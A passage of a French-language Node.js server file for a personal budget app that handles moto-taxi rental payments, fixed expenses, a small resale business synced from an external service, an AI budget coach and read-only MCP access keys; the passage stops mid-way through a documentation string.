function payAlert(v, forDriver) {
  const s = v.status, who = forDriver ? '' : ` (${v.driver_name || 'sans conducteur'})`;
  if (s.arrears > 0) return { kind: 'pay', t: 'bad', id: v.id, m: forDriver ? `${v.name} : semaine précédente pas soldée, retard ${fm(s.arrears)}.` : `${v.name}${who} : retard ${fm(s.arrears)} sur les semaines passées.` };
  if (s.balance < 0 && s.weekDaysLeft <= REMIND_DAYS) {
    const when = s.weekDaysLeft === 0 ? 'aujourd’hui' : `d’ici le ${frDate(s.weekEnd)}`;
    return { kind: 'pay', t: 'warn', id: v.id, m: forDriver ? `${v.name} : pensez à verser ${fm(-s.balance)} ${when}.` : `${v.name}${who} : reste ${fm(-s.balance)} à verser ${when}.` };
  }
  return null;
}
const contestAlert = (v) => {
  const n = v.payments.filter((p) => p.confirmed === 0);
  return n.length ? { kind: 'pay', t: 'bad', id: v.id, m: `${v.name} : ${v.driver_name || 'le conducteur'} conteste ${n.length} versement${n.length > 1 ? 's' : ''} (${n.map((p) => `${frDate(p.date)} ${fm(p.amount)}${p.contest_reason ? ` : « ${p.contest_reason} »` : ''}`).join(', ')}).` } : null;
};
const maintAlert = (v) => {
  const n = v.maint.filter((m) => m.by_driver && m.cost > 0 && m.confirmed == null);
  return n.length ? { kind: 'pay', t: 'warn', id: v.id, m: `${v.name} : ${v.driver_name || 'le conducteur'} déclare ${n.map((m) => `${KINDS[m.kind]}${m.label ? ' ' + m.label : ''} ${fm(m.cost)}`).join(', ')} à valider.` } : null;
};
const notesOf = (vehicles, forDriver) => vehicles.flatMap((v) => [oilAlert(v), payAlert(v, forDriver), forDriver ? null : contestAlert(v), forDriver ? null : maintAlert(v)]).filter(Boolean);

// --- Réglages ---
const getSetting = async (k) => (await one('SELECT value FROM settings WHERE key=?', k))?.value ?? null;
// Budget du jour : enregistré à partir d'un mois (clé daily_budget@AAAA-MM), valable jusqu'au prochain changement.
// Le changer ne modifie pas les mois d'avant. Ancienne clé daily_budget = valeur par défaut.
const dailyOf = async (month) => int((await one("SELECT value FROM settings WHERE key LIKE 'daily_budget@%' AND key<=? ORDER BY key DESC LIMIT 1", 'daily_budget@' + month))?.value ?? (await getSetting('daily_budget')) ?? 0) || 0;
A.get('/settings', async (req, res) => res.json({ daily_budget: await dailyOf(monthOf(req.query)), budget_start: ((await startsOf()).at(-1) || '').split('|')[0] }));
A.put('/settings', async (req, res) => {
  const v = req.body.daily_budget === '' || req.body.daily_budget == null ? 0 : int(req.body.daily_budget);
  if (!(v >= 0)) return bad(res, 'Montant invalide');
  await run('INSERT INTO settings (key,value) VALUES (?,?) ON CONFLICT (key) DO UPDATE SET value=excluded.value', 'daily_budget@' + monthOf(req.body), String(v)); // 0 = automatique
  res.json({ ok: true });
});

// Nouveau départ : date (aujourd'hui au plus tard) ; '' = annuler celui du mois. Les revenus mensuels déjà saisis ce mois-là sont ignorés,
// les dépenses fixes payées avant la date redeviennent « à payer ».
A.put('/budget-start', async (req, res) => {
  const date = String(req.body.date || ''), month = isMonth(req.body.month) ? req.body.month : date.slice(0, 7);
  if (date && (!isDate(date) || date > today())) return bad(res, 'Date invalide (pas dans le futur)');
  if (!isMonth(month)) return bad(res, 'Mois requis');
  const old = (await startsOf()).find((x) => x.startsWith(month));
  // re-choisir la date dans le même mois garde le repère des revenus du premier départ (le nouveau salaire reste compté)
  const inc = old ? old.split('|')[1] : (await one('SELECT coalesce(max(id),0) m FROM incomes')).m;
  const list = (await startsOf()).filter((x) => !x.startsWith(month)).concat(date ? [`${date}|${inc}`] : []).sort();
  await run('INSERT INTO settings (key,value) VALUES (?,?) ON CONFLICT (key) DO UPDATE SET value=excluded.value', 'budget_start', list.join(','));
  res.json({ ok: true });
});

// --- Dépenses fixes : une liste, cochée payée chaque mois (le paiement crée la dépense du mois) ---
// Fixes du mois : payées ce mois, ou valables ce mois (since/until) ; sauf celles passées en dépense simple ce mois-là.
// Enveloppe hebdo : prévu du mois = montant/semaine × jours suivis ÷ 7 ; payée quand les dépenses imputées l'atteignent.
// Fixe mensuelle : un paiement = payée (montant réellement payé).
const fixedOf = async (month, since = '') => {
  const dim = new Date(+month.slice(0, 4), +month.slice(5, 7), 0).getDate(), days = dim - (since ? +since.slice(8, 10) : 1) + 1;
  return (await q(`SELECT f.*, e.n, e.spent, e.last_date, e.checked FROM fixed_expenses f
    LEFT JOIN (SELECT fixed_id, count(*) AS n, sum(amount) AS spent, max(date) AS last_date, count(*) FILTER (WHERE imputed IS NULL) AS checked FROM expenses WHERE fixed_id IS NOT NULL AND substr(date,1,7)=? AND date>=? GROUP BY fixed_id) e ON e.fixed_id=f.id
    WHERE (e.n IS NOT NULL OR (f.active=1 AND coalesce(f.since,'')<=? AND (f.until IS NULL OR f.until>=?)))
      AND NOT EXISTS (SELECT 1 FROM expenses x WHERE x.skip_fixed=f.id AND substr(x.date,1,7)=? AND x.date>=?)
    ORDER BY coalesce(f.day, 99), f.label`, month, since, month, month, month, since)).map(({ n, spent, last_date, checked, ...f }) => {
    const paidAmount = spent || 0, paid_date = last_date || null;
    if (f.per !== 'week' && checked) return { ...f, paid: true, paid_date, paidAmount, amount: paidAmount };
    // mensuelle payée au fur et à mesure (dépenses imputées) : payée quand le prévu est atteint, left = reste du mois
    if (f.per !== 'week' && !n) return { ...f, paid: false, paid_date, paidAmount, amount: f.amount };
    if (f.per !== 'week') return { ...f, paid: paidAmount >= f.amount, paid_date, paidAmount, amount: Math.max(f.amount, paidAmount), budget: f.amount, left: Math.max(0, f.amount - paidAmount), payments: n || 0 };
    const target = Math.round((f.amount * days) / 7);
    return { ...f, weekly: f.amount, target, paid: paidAmount >= target, paid_date, paidAmount, payments: n || 0, amount: Math.max(target, paidAmount) };
  });
};
// Dépense du jour dont la description correspond à une dépense fixe (« carburant moto » → Carburant) : imputée dessus.
const envelopeFor = async (note, date) => {
  const w = String(note || '').toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').split(/[^a-z0-9]+/).filter((x) => x.length >= 3);
  if (!w.length) return null;
  const month = date.slice(0, 7);
  const envs = await q("SELECT id, label FROM fixed_expenses WHERE active=1 AND coalesce(since,'')<=? AND (until IS NULL OR until>=?)", month, month);
  return envs.find((f) => { const l = f.label.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').split(/[^a-z0-9]+/)[0]; return l.length >= 3 && w.some((x) => x.startsWith(l) || l.startsWith(x)); }) || null;
};
// fixed_id choisi dans la liste : id = imputer sur cette fixe, 0 = dépense du jour, vide = d'après la description
const imputeOn = async (fixedId, note, date) => {
  if (fixedId === 0 || fixedId === '0') return null;
  if (int(fixedId) > 0) return (await one('SELECT id, label FROM fixed_expenses WHERE id=?', int(fixedId))) || null;
  return envelopeFor(note, date);
};
const cleanFixed = (b) => {
  const f = { label: String(b.label || '').trim().slice(0, 60), amount: int(b.amount), day: b.day === '' || b.day == null ? null : int(b.day), per: b.per === 'week' ? 'week' : 'month' };
  return f.label && f.amount > 0 && (f.day === null || (f.day >= 1 && f.day <= 31)) ? f : null;
};
A.get('/fixed', async (req, res) => { const month = isMonth(req.query.month) ? req.query.month : today().slice(0, 7); res.json(await fixedOf(month, (await startOf(month)).since)); });
A.post('/fixed', async (req, res) => {
  const f = cleanFixed(req.body);
  if (!f) return bad(res, 'Nom, montant et jour (1 à 31) valides requis');
  res.json(await one('INSERT INTO fixed_expenses (label,amount,day,since,per) VALUES (?,?,?,?,?) RETURNING *', f.label, f.amount, f.day, monthOf(req.body), f.per));
});
// Modifier à partir du mois choisi : si elle existait avant, l'ancienne version s'arrête au mois précédent
// et une nouvelle prend le relais (les mois passés gardent leur nom et leur montant).
A.put('/fixed/:id', async (req, res) => {
  const f = cleanFixed(req.body), month = monthOf(req.body), id = int(req.params.id);
  if (!f) return bad(res, 'Nom, montant et jour (1 à 31) valides requis');
  const old = await one('SELECT * FROM fixed_expenses WHERE id=?', id);
  if (!old) return bad(res, 'Dépense fixe introuvable', 404);
  if ((old.since || '') >= month) return res.json({ ok: !!(await run('UPDATE fixed_expenses SET label=?, amount=?, day=?, per=? WHERE id=?', f.label, f.amount, f.day, f.per, id)) });
  const c = await pool.connect();
  try {
    await c.query('BEGIN');
    const x = async (sql, ...p) => (await c.query(toPg(sql), p)).rows;
    const [n] = await x('INSERT INTO fixed_expenses (label,amount,day,since,until,per) VALUES (?,?,?,?,?,?) RETURNING id', f.label, f.amount, f.day, month, old.until, f.per);
    await x('UPDATE fixed_expenses SET until=? WHERE id=?', prevMonth(month), id);
    // paiements et remplacements de ce mois et après : rattachés à la nouvelle version
    await x(`UPDATE expenses SET fixed_id=?, note=${old.per === 'week' ? 'note' : 'CASE WHEN imputed=1 THEN note ELSE ? END'} WHERE fixed_id=? AND substr(date,1,7)>=?`, ...(old.per === 'week' ? [n.id, id, month] : [n.id, f.label, id, month]));
    await x('UPDATE expenses SET skip_fixed=? WHERE skip_fixed=? AND substr(date,1,7)>=?', n.id, id, month);
    await c.query('COMMIT');
  } catch (e) { await c.query('ROLLBACK'); throw e; } finally { c.release(); }
  res.json({ ok: true });
});
// Retirée à partir du mois choisi ; les mois d'avant et les paiements déjà faits ne changent pas
A.delete('/fixed/:id', async (req, res) => {
  const month = monthOf(req.query), id = int(req.params.id);
  const f = await one('SELECT * FROM fixed_expenses WHERE id=?', id);
  if (!f) return bad(res, 'Dépense fixe introuvable', 404);
  res.json({ ok: !!((f.since || '') >= month ? await run('UPDATE fixed_expenses SET active=0 WHERE id=?', id) : await run('UPDATE fixed_expenses SET until=? WHERE id=?', prevMonth(month), id)) });
});
// Cas particulier : ce mois-ci, la dépense fixe est payée comme une dépense simple (comptée dans les dépenses du jour).
// Supprimer cette dépense simple remet la fixe « à payer ».
A.post('/fixed/:id/simple', async (req, res) => {
  const month = monthOf(req.body), id = int(req.params.id), amount = int(req.body.amount);
  const f = await one('SELECT * FROM fixed_expenses WHERE id=?', id);
  if (!f) return bad(res, 'Dépense fixe introuvable', 404);
  if (!(amount > 0)) return bad(res, 'Montant invalide');
  const { since } = await startOf(month);
  let date = month === today().slice(0, 7) ? today() : `${month}-01`;
  if (date < since) date = since; // après un nouveau départ, comptée à partir de sa date
  // dépenses imputées (carburant au fur et à mesure) : gardées, redevenues dépenses du jour
  await run('UPDATE expenses SET fixed_id=NULL, imputed=NULL WHERE fixed_id=? AND imputed=1 AND substr(date,1,7)=? AND date>=?', id, month, since);
  await run('DELETE FROM expenses WHERE (fixed_id=? OR skip_fixed=?) AND substr(date,1,7)=? AND date>=?', id, id, month, since);
  await run('INSERT INTO expenses (date,amount,note,skip_fixed) VALUES (?,?,?,?)', date, amount, String(req.body.note || f.label).slice(0, 120), id);
  res.json({ ok: true });
});
// Cocher / décocher « payé » pour un mois : crée ou supprime la dépense correspondante
A.post('/fixed/:id/pay', async (req, res) => {
  const month = isMonth(req.body.month) ? req.body.month : today().slice(0, 7), id = int(req.params.id);
  const f = await one('SELECT * FROM fixed_expenses WHERE id=?', id);
  if (!f) return bad(res, 'Dépense fixe introuvable', 404);
  const { since } = await startOf(month);
  if (f.per === 'week') {
    if (req.body.paid) await run('INSERT INTO expenses (date,amount,note,fixed_id) VALUES (?,?,?,?)', month === today().slice(0, 7) ? today() : `${month}-01`, f.amount, f.label, id);
    else await run('DELETE FROM expenses WHERE id=(SELECT max(id) FROM expenses WHERE fixed_id=? AND substr(date,1,7)=? AND date>=?)', id, month, since);
    return res.json({ ok: true });
  }
  // après un nouveau départ, le paiement d'avant la date reste dans l'historique : la fixe est à recocher
  await run('DELETE FROM expenses WHERE fixed_id=? AND substr(date,1,7)=? AND date>=? AND imputed IS NULL', id, month, since);
  if (req.body.paid) {
    const { s: spent } = await one('SELECT coalesce(sum(amount),0) s FROM expenses WHERE fixed_id=? AND substr(date,1,7)=? AND date>=?', id, month, since);
    const amount = req.body.amount ? int(req.body.amount) : f.amount - spent;
    if (!req.body.amount && amount <= 0) return res.json({ ok: true }); // déjà atteint par les dépenses imputées
    if (!(amount > 0)) return bad(res, 'Montant invalide');
    // date : aujourd'hui pour le mois en cours, sinon le jour prévu (ou le 1er) du mois choisi
    const dim = new Date(+month.slice(0, 4), +month.slice(5, 7), 0).getDate();
    const date = month === today().slice(0, 7) ? today() : `${month}-${String(Math.min(f.day || 1, dim)).padStart(2, '0')}`;
    await run('INSERT INTO expenses (date,amount,note,fixed_id) VALUES (?,?,?,?)', date, amount, f.label, id);
  }
  res.json({ ok: true });
});

// --- Commerce ---
const dayOf = (ms) => new Date(ms).toLocaleDateString('sv-SE', { timeZone: TZ });
A.get('/commerce', async (_, res) => {
  // synchro automatique avec Mon Colis à l'ouverture, au plus toutes les 10 min (une erreur n'empêche pas l'affichage)
  let syncError = null;
  if (process.env.MON_COLIS_KEY && Date.now() - int((await getSetting('mc_synced_at')) || 0) > 600000) syncError = await syncMonColis().then(() => null, (e) => e.message);
  // (pas de « ? » littéral dans le SQL : toPg le prendrait pour un paramètre)
  const [rows, sales] = await Promise.all([q('SELECT id, ext_id, title, qty, cost, sale_price, status, bought_at, photo_v FROM stock_items WHERE archived=0 ORDER BY bought_at DESC, id DESC'), q('SELECT * FROM sales ORDER BY date DESC, id DESC')]);
  const items = rows.map(({ photo_v, ...it }) => ({ ...it, photo_url: photo_v ? `/api/commerce/photo/${it.id}?v=${photo_v}` : null }));
  res.json({ ...commerceStats(items, sales), linked: !!process.env.MON_COLIS_KEY, syncError });
});
// Importe / met à jour les articles du compte admin de Mon Colis (coût de revient calculé là-bas). Les ventes restent ici.
A.post('/commerce/sync', async (_, res) => {
  if (!process.env.MON_COLIS_KEY) return bad(res, 'Liaison Mon Colis non configurée (MON_COLIS_KEY)');
  try { res.json(await syncMonColis()); } catch (e) { bad(res, e.message, 502); }
});
async function syncMonColis() {
  const base = process.env.MON_COLIS_URL || 'https://colis.johnyftr.com';
  const r = await fetch(`${base}/api/export/articles`, { headers: { authorization: `Bearer ${process.env.MON_COLIS_KEY}` }, signal: AbortSignal.timeout(20000) }).catch(() => null);
  if (!r?.ok) throw new Error(`Mon Colis ne répond pas (${r?.status ?? 'réseau'})`);
  const { articles = [] } = await r.json();
  let added = 0, updated = 0;
  const photos = [];
  for (const a of articles) {
    if (!a?.id || !a.title || !(a.qty > 0)) continue;
    const row = await one(`INSERT INTO stock_items (ext_id,title,qty,cost,sale_price,status,bought_at) VALUES (?,?,?,?,?,?,?)
      ON CONFLICT (ext_id) DO UPDATE SET title=excluded.title, qty=excluded.qty, cost=excluded.cost, sale_price=excluded.sale_price, status=excluded.status
      RETURNING id, photo_v, (xmax = 0) AS inserted`, 'mc:' + a.id, String(a.title).slice(0, 200), int(a.qty), int(a.costAr) || 0, int(a.salePriceAr) || null,
      a.freightPending ? `${a.status || 'En route'} · fret à confirmer` : a.status || null, dayOf(a.createdAt || Date.now()));
    row.inserted ? added++ : updated++;
    if (a.imageV && a.imageV !== row.photo_v) photos.push([row.id, a.id, a.imageV]);
  }
  // photos nouvelles ou changées, 4 à la fois
  for (let i = 0; i < photos.length; i += 4) await Promise.all(photos.slice(i, i + 4).map(async ([id, extId, v]) => {
    const p = await fetch(`${base}/api/export/articles/${extId}/image`, { headers: { authorization: `Bearer ${process.env.MON_COLIS_KEY}` }, signal: AbortSignal.timeout(15000) }).catch(() => null);
    const type = p?.headers.get('content-type') || '';
    if (p?.ok && /^image\/(jpeg|png|webp|gif)$/.test(type)) await run('UPDATE stock_items SET photo=?, photo_type=?, photo_v=? WHERE id=?', Buffer.from(await p.arrayBuffer()), type, v, id);
  }));
  await run('INSERT INTO settings (key,value) VALUES (?,?) ON CONFLICT (key) DO UPDATE SET value=excluded.value', 'mc_synced_at', String(Date.now()));
  return { added, updated };
}
A.post('/commerce/items', async (req, res) => {
  const title = String(req.body.title || '').trim().slice(0, 200), qty = int(req.body.qty), cost = int(req.body.cost), date = req.body.date || today();
  if (!title || !(qty > 0) || !(cost >= 0) || !isDate(date)) return bad(res, 'Nom, quantité, coût total et date requis');
  res.json(await one('INSERT INTO stock_items (title,qty,cost,sale_price,bought_at) VALUES (?,?,?,?,?) RETURNING *', title, qty, cost, int(req.body.sale_price) || null, date));
});
// Retiré de la liste (et du budget) sans perdre l'historique ; un article importé ne revient pas à la synchro
A.delete('/commerce/items/:id', async (req, res) => res.json({ ok: !!(await run('UPDATE stock_items SET archived=1 WHERE id=?', int(req.params.id))) }));
A.post('/commerce/items/:id/sales', async (req, res) => {
  const it = await one('SELECT qty, (SELECT coalesce(sum(qty),0) FROM sales WHERE item_id=stock_items.id) AS sold FROM stock_items WHERE id=?', int(req.params.id));
  if (!it) return bad(res, 'Article introuvable', 404);
  const qty = int(req.body.qty), amount = int(req.body.amount), date = req.body.date || today();
  if (!(qty > 0) || !(amount >= 0) || !isDate(date)) return bad(res, 'Quantité, montant et date requis');
  if (qty > it.qty - it.sold) return bad(res, `Il ne reste que ${it.qty - it.sold} en stock`);
  res.json(await one('INSERT INTO sales (item_id,date,qty,amount,note) VALUES (?,?,?,?,?) RETURNING *', int(req.params.id), date, qty, amount, String(req.body.note || '').slice(0, 120)));
});
A.delete('/sales/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM sales WHERE id=?', int(req.params.id))) }));

// Chiffres d'un mois (revenus, dépenses, fixes, santé du budget) : utilisés par le bilan et par le coach
async function monthData(month) {
  const { since, inc } = await startOf(month);
  const [sources, expenses, { s: taxiIncome }, fixed, dailyBudget, { s: salesIncome }, { s: invest }] = await Promise.all([
    q(`SELECT source, amount, coalesce(once,0) AS once FROM incomes WHERE ${INC_SINCE}`, month, since, inc),
    q('SELECT date, amount, note, fixed_id, category FROM expenses WHERE substr(date,1,7)=? AND date>=?', month, since),
    one('SELECT coalesce(sum(amount),0) s FROM payments WHERE substr(date,1,7)=? AND date>=?', month, since),
    fixedOf(month, since),
    dailyOf(month),
    one('SELECT coalesce(sum(s.amount),0) s FROM sales s JOIN stock_items i ON i.id=s.item_id WHERE i.archived=0 AND substr(s.date,1,7)=? AND s.date>=?', month, since),
    one('SELECT coalesce(sum(cost),0) s FROM stock_items WHERE substr(bought_at,1,7)=? AND bought_at>=? AND archived=0', month, since),
  ]);
  // ventes du commerce = revenu du mois ; achats de marchandise du mois = réservés comme une dépense
  const health = budgetHealth(sources.reduce((s, x) => s + x.amount, 0) + taxiIncome + salesIncome, expenses, month, today(), { fixed, dailyBudget: int(dailyBudget || 0) || 0, invest, firstDay: since ? +since.slice(8, 10) : 1 });
  return { month, since, sources, expenses, taxiIncome, salesIncome, fixed, health };
}

// --- Coach : analyse des 6 derniers mois + chat (IA via la passerelle Neon, sinon réponses calculées) ---
async function coachAnalysis() {
  // 6 derniers mois au plus, à partir du premier mois qui a des données (chaque mois coûte une dizaine de requêtes)
  const cur = today().slice(0, 7), list = [cur];
  const { m: first } = await one(`SELECT least((SELECT min(substr(date,1,7)) FROM expenses), (SELECT min(month) FROM incomes), (SELECT min(substr(date,1,7)) FROM payments)) m`);
  while (list.length < 6 && first && prevMonth(list[0]) >= first) list.unshift(prevMonth(list[0]));
  const [months, rows] = await Promise.all([Promise.all(list.map(monthData)), q(vehiclesQuery)]);
  const vs = await withStatus(rows);
  const fleet = { weekly: vs.reduce((t, v) => t + v.weekly_amount, 0), arrears: vs.reduce((t, v) => t + v.status.arrears, 0), late: vs.filter((v) => v.status.arrears > 0).length };
  return analyze(months, today(), fleet);
}
const AI_MODEL = process.env.AI_MODEL || 'gpt-oss-120b';
// Renvoie le texte de l'IA, ou { error } si elle n'est pas joignable (pas de crédits, pas de clé, délai dépassé)
async function askAI(messages, analysis) {
  const base = process.env.NEON_AI_GATEWAY_BASE_URL, key = process.env.NEON_AI_GATEWAY_TOKEN;
  if (!base || !key) return { error: 'Passerelle IA non configurée' };
  try {
    const r = await fetch(`${base}/v1/chat/completions`, {
      method: 'POST', signal: AbortSignal.timeout(45000),
      headers: { authorization: `Bearer ${key}`, 'content-type': 'application/json' },
      body: JSON.stringify({ model: AI_MODEL, temperature: 0.3, max_tokens: 900,
        messages: [{ role: 'system', content: `${SYSTEM_PROMPT}\n\nAnalyse du ${analysis.today} :\n${JSON.stringify(analysis)}` }, ...messages] }),
    });
    const j = await r.json().catch(() => ({}));
    if (!r.ok) return { error: r.status === 403 ? 'IA pas encore activée : crédits à ajouter sur Neon (Billing)' : `IA indisponible (${r.status})` };
    const text = j.choices?.[0]?.message?.content?.trim();
    return text ? { text } : { error: 'Réponse IA vide' };
  } catch (e) { return { error: e.name === 'TimeoutError' ? 'IA trop lente' : 'IA injoignable' }; }
}
A.get('/coach', async (_, res) => res.json(await coachAnalysis()));
A.post('/coach/chat', async (req, res) => {
  // historique envoyé par la page : 10 derniers messages, texte seulement
  const messages = (Array.isArray(req.body.messages) ? req.body.messages : []).slice(-10)
    .filter((m) => (m?.role === 'user' || m?.role === 'assistant') && typeof m.content === 'string' && m.content.trim())
    .map((m) => ({ role: m.role, content: m.content.slice(0, 2000) }));
  if (messages.at(-1)?.role !== 'user') return bad(res, 'Question requise');
  const analysis = await coachAnalysis(), ai = await askAI(messages, analysis);
  res.json(ai.text ? { reply: ai.text, source: 'ia' } : { reply: fallbackReply(messages.at(-1).content, analysis), source: 'analyse', note: ai.error });
});

// KPI pour décider
A.get('/dashboard', async (req, res) => {
  const month = isMonth(req.query.month) ? req.query.month : today().slice(0, 7);
  const [{ since, sources, expenses, taxiIncome, salesIncome, fixed, health }, todayItems, todayIncomes, rows] = await Promise.all([
    monthData(month),
    q("SELECT e.id, e.amount, e.note, e.category, e.fixed_id, f.label AS envelope FROM expenses e LEFT JOIN fixed_expenses f ON f.id=e.fixed_id WHERE e.date=? AND (e.fixed_id IS NULL OR f.per='week' OR e.imputed=1) ORDER BY e.id DESC", today()),
    q('SELECT id, amount, source FROM incomes WHERE date=? AND once=1 ORDER BY id DESC', today()),
    q(vehiclesQuery),
  ]);

  const byDay = {};
  for (const e of expenses) if (!e.fixed_id && e.category !== 'imprevu' && e.category !== 'epargne') byDay[e.date] = (byDay[e.date] || 0) + e.amount; // graphique : dépenses courantes
  const full = await withStatus(rows), vehicles = full.map(({ payments, maint, loans, promos, photo, driver_photo, ...v }) => v);
  const fleet = {
    count: vehicles.length,
    weekly: vehicles.reduce((s, v) => s + v.weekly_amount, 0),
    owed: vehicles.reduce((s, v) => s + Math.max(0, -v.status.balance), 0),
    late: vehicles.filter((v) => v.status.arrears > 0).length,
    arrears: vehicles.reduce((s, v) => s + v.status.arrears, 0),
    oilDue: vehicles.filter((v) => v.status.oil?.due).length,
  };

  const advice = [];
  if (health.level === 'lourd') advice.push({ t: 'bad', m: `Dépenses lourdes : projection ${fm(health.projected)} > revenu ${fm(health.income)}. Limitez-vous à ${fm(health.canSpendPerDay ?? 0)}/jour.` });
  else if (health.level === 'attention') advice.push({ t: 'warn', m: `Attention : ${Math.round((health.projected / (health.income || 1)) * 100)}% du revenu sera dépensé à ce rythme.` });
  const day = today().slice(0, 7) === month ? +today().slice(8, 10) : 99;
  // après un nouveau départ, une fixe prévue avant sa date n'est pas « en retard » : juste à payer avec le nouveau budget
  for (const f of fixed) if (!f.paid && f.day && f.day <= day && f.day >= (since ? +since.slice(8, 10) : 1)) advice.push({ t: 'warn', m: `Dépense fixe « ${f.label} » (${fm(f.amount)}, le ${f.day}) pas encore cochée payée.` });
  if (health.todayHeavy) advice.push({ t: 'warn', m: `Aujourd’hui : ${fm(health.todaySpent)} dépensé, budget/jour ${fm(health.dailyBudget)}.` });
  advice.push(...notesOf(full, false));
  if (health.level === 'ok' && health.savingRate >= 20) advice.push({ t: 'good', m: `Bon rythme : ${health.savingRate}% du revenu épargné.` });

  res.json({
    month, since, health, sources, taxiIncome, salesIncome, byDay, fleet, advice, fixed,
    // dépenses du jour une par une ; leur somme = health.todaySpent
    todayItems, todayIncomes,
    ranking: vehicles.map((v) => ({ id: v.id, name: v.name, driver: v.driver_name, score: v.status.score, balance: v.status.balance, arrears: v.status.arrears })).sort((a, b) => b.score - a.score),
  });
});
// Photo d'un article du commerce : l'empreinte v (12 car.) est exigée, l'URL change avec la photo -> cache long
app.get('/api/commerce/photo/:id', async (req, res) => {
  await init();
  const r = await one('SELECT photo, photo_type FROM stock_items WHERE id=? AND photo_v=?', int(req.params.id), String(req.query.v || ''));
  if (!r?.photo) return res.status(404).end();
  res.set({ 'content-type': r.photo_type, 'cache-control': 'public, max-age=31536000, immutable', 'x-content-type-options': 'nosniff' }).send(r.photo);
});
// Rappels (vidange + versement) pour l'admin ou le conducteur connecté
app.get('/api/notifications', auth(), async (req, res) => {
  const driver = req.user.role === 'driver';
  const vs = driver ? await q(vehiclesQuery + ' WHERE v.driver_id=?', req.user.id) : await q(vehiclesQuery);
  res.json(notesOf(await withStatus(vs), driver));
});
// --- Conducteur ---
app.get('/api/driver/vehicles', auth('driver'), async (req, res) => res.json(await withStatus(await q(vehiclesQuery + ' WHERE v.driver_id=?', req.user.id))));
// Empreinte de tout ce que voit le conducteur : la page l'interroge toutes les quelques secondes et ne recharge que si elle change.
// shortcut: sondage court (pas de WebSocket/SSE) ; suffisant pour quelques conducteurs, passer à un canal temps réel si la flotte grossit.
app.get('/api/driver/sync', auth('driver'), async (req, res) => res.json(await autoAccept().then(() => one(`SELECT md5(concat(
  (SELECT string_agg(concat_ws(',', id, date, amount, confirmed), ';' ORDER BY id) FROM payments WHERE vehicle_id IN (SELECT id FROM vehicles WHERE driver_id=$1)), '|',
  (SELECT string_agg(concat_ws(',', id, date, kind, amount), ';' ORDER BY id) FROM loans WHERE vehicle_id IN (SELECT id FROM vehicles WHERE driver_id=$1)), '|',
  (SELECT string_agg(concat_ws(',', id, cost, paid_by, owner_share, confirmed), ';' ORDER BY id) FROM oil_changes WHERE vehicle_id IN (SELECT id FROM vehicles WHERE driver_id=$1)), '|',
  (SELECT string_agg(concat_ws(',', id, weekly_amount, start_date, current_km, last_oil_km, last_oil_date, oil_interval_km, oil_interval_days), ';' ORDER BY id) FROM vehicles WHERE driver_id=$1), '|',
  (SELECT string_agg(concat_ws(',', id, vehicle_id, date_from, date_to, pct), ';' ORDER BY id) FROM promos))) AS sig`, req.user.id))));
// Le conducteur confirme (1) ou conteste (0, raison obligatoire) un versement saisi par l'admin
app.post('/api/driver/payments/:id/confirm', auth('driver'), async (req, res) => {
  const reason = String(req.body.reason || '').trim().slice(0, 200);
  if (!req.body.ok && !reason) return bad(res, 'Indiquez la raison de la contestation');
  const ok = await run('UPDATE payments SET confirmed=?, contest_reason=? WHERE id=? AND confirmed IS NULL AND vehicle_id IN (SELECT id FROM vehicles WHERE driver_id=?)', req.body.ok ? 1 : 0, req.body.ok ? null : reason, int(req.params.id), req.user.id);
  if (!ok) return bad(res, 'Versement déjà accepté ou introuvable', 409);
  res.json({ ok: true });
});
// Le conducteur déclare un entretien (vidange : km obligatoire). S'il indique un coût, c'est lui qui a payé :
// la part du propriétaire (50 % vidange, 100 % pièce) sera déduite après validation par l'admin.
app.post('/api/driver/maint', auth('driver'), async (req, res) => {
  const v = await one('SELECT * FROM vehicles WHERE id=? AND driver_id=?', int(req.body.vehicle_id), req.user.id);
  if (!v) return res.status(404).json({ error: 'Véhicule introuvable' });
  if (req.body.kind === 'vidange' && !(int(req.body.km) > 0)) return bad(res, 'Kilométrage obligatoire');
  const m = cleanMaint({ ...req.body, date: today(), paid_by: 'driver', owner_share: req.body.kind === 'vidange' ? 50 : 100 }, v);
  if (typeof m === 'string') return bad(res, m);
  res.json({ ok: true, nextKm: await saveMaint(v, m, 1) });
});
app.post('/api/driver/km', auth('driver'), async (req, res) => {
  const km = int(req.body.km);
  if (!(km >= 0)) return bad(res, 'Kilométrage invalide');
  const ok = await run('UPDATE vehicles SET current_km=? WHERE id=? AND driver_id=?', km, int(req.body.vehicle_id), req.user.id);
  res.json({ ok: !!ok });
});

// --- MCP : Claude se connecte à l'app (lecture seule) avec une clé générée dans l'onglet App ---
// La clé n'est jamais stockée : seulement son empreinte SHA-256 (settings.mcp_key_hash).
const sha = (t) => crypto.createHash('sha256').update(t).digest('hex');
A.get('/mcp-key', async (_, res) => res.json({ active: !!(await getSetting('mcp_key_hash')), created: await getSetting('mcp_key_created') }));
A.post('/mcp-key', async (_, res) => {
  const key = 'mr_' + crypto.randomBytes(24).toString('hex');
  await run("INSERT INTO settings (key,value) VALUES ('mcp_key_hash',?) ON CONFLICT (key) DO UPDATE SET value=excluded.value", sha(key));
  await run("INSERT INTO settings (key,value) VALUES ('mcp_key_created',?) ON CONFLICT (key) DO UPDATE SET value=excluded.value", today());
  res.json({ key }); // montrée une seule fois
});
A.delete('/mcp-key', async (_, res) => { await run("DELETE FROM settings WHERE key IN ('mcp_key_hash','mcp_key_created')"); res.json({ ok: true }); });
const mcpKeyOk = async (req) => {
  const key = (req.headers.authorization || '').replace(/^Bearer\s+/i, ''), stored = await getSetting('mcp_key_hash');
  return !!(key && stored) && crypto.timingSafeEqual(Buffer.from(sha(key), 'hex'), Buffer.from(stored, 'hex'));
};
const MONTH_ARG = { type: 'object', properties: { month: { type: 'string', pattern: '^\\d{4}-\\d{2}$', description: 'Mois AAAA-MM (défaut : mois en cours)' } }, additionalProperties: false };
const NO_ARG = { type: 'object', properties: {}, additionalProperties: false };
const monthArg = (a) => { if (a.month != null && !isMonth(a.month)) throw new Error('month doit être au format AAAA-MM'); return a.month || today().slice(0, 7); };
const fleetOf = async () => (await withStatus(await q(vehiclesQuery))).map(({ photo, driver_photo, driver_phone, ...v }) => v); // ni photos ni téléphones
const KPI_DOC = `Mon Revenu : budget personnel + taxis moto/vélo loués à des conducteurs + petit commerce (achats en Chine revendus). Montants en ariary (Ar), fuseau Indian/Antananarivo.
BUDGET D'UN MOIS (health) :
